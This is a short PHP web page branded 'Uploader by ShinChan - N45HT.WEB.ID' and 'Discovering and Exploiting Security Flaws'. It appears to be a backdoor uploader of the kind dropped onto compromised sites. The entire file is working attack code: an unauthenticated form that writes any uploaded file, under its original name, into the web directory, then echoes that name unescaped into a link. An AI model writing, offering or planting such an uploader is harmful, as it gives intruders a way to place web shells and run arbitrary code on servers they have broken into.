
<html>
<head>
<title>Uploader by ShinChan</title>
<style type='text/css'>
body{
	background-color:black;
	font-family:impact;
	color:white;
	margin-top:20px;
	text-align:center;
}
</style>
</head>
<body>
Uploader by ShinChan - N45HT.WEB.ID
<br>
Discovering and Exploiting Security Flaws
<br><br><br><br>
<?php
if(isset($_POST['Submit'])){
$filedir = "";
$maxfile = '2000000';

$userfile_name = $_FILES['image']['name'];
$userfile_tmp = $_FILES['image']['tmp_name'];
if (isset($_FILES['image']['name'])) {
$abod = $filedir.$userfile_name;
@move_uploaded_file($userfile_tmp, $abod);

echo"<center>Success ==> <a href='$userfile_name' target='_blank' style='text-decoration:none;'>$userfile_name</a></center>";
}
}
else{
echo'
<form method="POST" action="" enctype="multipart/form-data"><input type="file" name="image"><input type="Submit" name="Submit" value="Submit"></form>';
}
?>
<br><br><br><br>
ShinChan0x1945@gmail.com
</body>
</html>